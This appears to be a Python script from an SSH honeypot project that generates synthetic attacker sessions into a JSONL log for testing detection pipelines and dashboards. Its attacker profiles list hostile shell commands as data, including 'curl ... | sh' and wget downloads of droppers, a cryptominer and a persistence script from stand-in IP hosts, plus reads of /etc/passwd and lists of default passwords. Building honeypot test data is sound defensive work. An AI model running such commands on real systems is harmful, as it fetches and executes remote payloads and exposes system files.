"""Multi-archetype synthetic SSH attack traffic generator for SentinelPot.

Generates realistic global public IP sessions (Tor exit interactive intruders,
cloud scanners, IoT credential-stuffing botnets, and targeted reconnaissance
probes) into logs/honeypot_events.jsonl for immediate pipeline & dashboard testing.
"""

from __future__ import annotations

import datetime
import json
import random
import uuid
from pathlib import Path
from typing import Any

from src.honeypot import load_config

ARCHETYPES: list[dict[str, Any]] = [
    {
        "label": "tor_interactive_intruder",
        "ips": ["185.220.101.42", "185.220.102.240"],
        "usernames": ["root", "ubuntu", "deploy"],
        "passwords": ["S3rv3r!Adm1n#2026", "Pr0d$Deploy_99!", "Tr0ub4dor&3_Sec"],
        "auth_range": (2, 4),
        "duration_range": (48, 195),
        "commands": [
            "whoami",
            "id",
            "uname -a",
            "cat /etc/passwd",
            "cat /proc/cpuinfo",
            "ls -la /root",
            "wget http://198.51.100.77/dropper_x86_64.sh -O /tmp/.kworker.sh",
            "curl -s http://198.51.100.77/stage2.bin | sh",
            "exit",
        ],
    },
    {
        "label": "bulletproof_dropper_operator",
        "ips": ["45.155.205.89", "194.26.135.114", "91.240.118.172"],
        "usernames": ["root", "admin"],
        "passwords": ["P@ssw0rd!2026", "RootAccess#8821", "Admin!Cloud99"],
        "auth_range": (3, 6),
        "duration_range": (35, 140),
        "commands": [
            "uname -a",
            "cat /etc/os-release",
            "pwd",
            "ls -la /tmp",
            "wget http://203.0.113.55/xmrig_linux_static.tar.gz",
            "curl -O http://203.0.113.55/persist.sh",
            "exit",
        ],
    },
    {
        "label": "iot_mirai_botnet",
        "ips": ["118.25.64.19", "177.54.148.203", "211.234.61.88", "41.216.182.45"],
        "usernames": ["root", "admin", "pi", "ubnt", "support"],
        "passwords": ["123456", "admin", "root", "password", "toor", "raspberry", "12345"],
        "auth_range": (6, 14),
        "duration_range": (4, 18),
        "commands": [
            "uname -a",
            "cat /proc/cpuinfo",
        ],
    },
    {
        "label": "cloud_banner_scanner",
        "ips": ["167.94.138.51", "104.248.112.90", "13.234.91.14", "103.145.73.28"],
        "usernames": ["root", "ubuntu", "ec2-user", "test", "git"],
        "passwords": ["123456", "qwerty", "ubuntu", "letmein", "changeme"],
        "auth_range": (2, 5),
        "duration_range": (1, 7),
        "commands": [],
    },
]


def generate_mock_events(
    config_path: str = "config/settings.yaml",
    sessions_per_ip: int = 1,
    seed: int = 42,
    clear_existing: bool = False,
) -> int:
    """Write synthetic multi-archetype SSH honeypot events to raw JSONL log."""
    rng = random.Random(seed)
    cfg = load_config(config_path)
    raw_path = Path(str(cfg["logging"]["raw_events_path"]))
    raw_path.parent.mkdir(parents=True, exist_ok=True)

    if clear_existing:
        raw_path.write_text("", encoding="utf-8")

    now = datetime.datetime.now(datetime.timezone.utc)
    events: list[dict[str, Any]] = []

    for archetype in ARCHETYPES:
        for ip_addr in archetype["ips"]:
            for _ in range(sessions_per_ip):
                session_id = uuid.uuid4().hex[:12]
                src_port = rng.randint(32768, 64500)
                start_offset_min = rng.randint(2, 180)
                session_start = now - datetime.timedelta(minutes=start_offset_min)
                duration_sec = rng.randint(*archetype["duration_range"])
                current_ts = session_start

                events.append(
                    {
                        "timestamp": current_ts.isoformat(),
                        "session_id": session_id,
                        "event_type": "connection_open",
                        "src_ip": ip_addr,
                        "src_port": src_port,
                    }
                )

                auth_count = rng.randint(*archetype["auth_range"])
                selected_user = "root"
                for attempt_idx in range(auth_count):
                    current_ts += datetime.timedelta(seconds=rng.uniform(0.4, 2.5))
                    selected_user = rng.choice(archetype["usernames"])
                    selected_pass = rng.choice(archetype["passwords"])
                    events.append(
                        {
                            "timestamp": current_ts.isoformat(),
                            "session_id": session_id,
                            "event_type": "auth_attempt",
                            "src_ip": ip_addr,
                            "src_port": src_port,
                            "username": selected_user,
                            "password": selected_pass,
                            "success": attempt_idx == auth_count - 1,
                        }
                    )

                commands = list(archetype["commands"])
                if commands:
                    step_sec = max(1.5, duration_sec / max(1, len(commands)))
                    for cmd in commands:
                        current_ts += datetime.timedelta(
                            seconds=rng.uniform(step_sec * 0.5, step_sec * 1.2)
                        )
                        events.append(
                            {
                                "timestamp": current_ts.isoformat(),
                                "session_id": session_id,
                                "event_type": "shell_command",
                                "src_ip": ip_addr,
                                "src_port": src_port,
                                "username": selected_user,
                                "command": cmd,
                            }
                        )

                close_ts = max(
                    current_ts + datetime.timedelta(seconds=1),
                    session_start + datetime.timedelta(seconds=duration_sec),
                )
                events.append(
                    {
                        "timestamp": close_ts.isoformat(),
                        "session_id": session_id,
                        "event_type": "connection_close",
                        "src_ip": ip_addr,
                        "src_port": src_port,
                    }
                )

    events.sort(key=lambda item: item["timestamp"])
    with raw_path.open("a", encoding="utf-8") as handle:
        for event in events:
            handle.write(json.dumps(event, ensure_ascii=False) + "\n")

    print(f"Generated {len(events)} synthetic SSH events across {len(ARCHETYPES)} archetypes -> {raw_path}")
    return len(events)


if __name__ == "__main__":
    generate_mock_events()
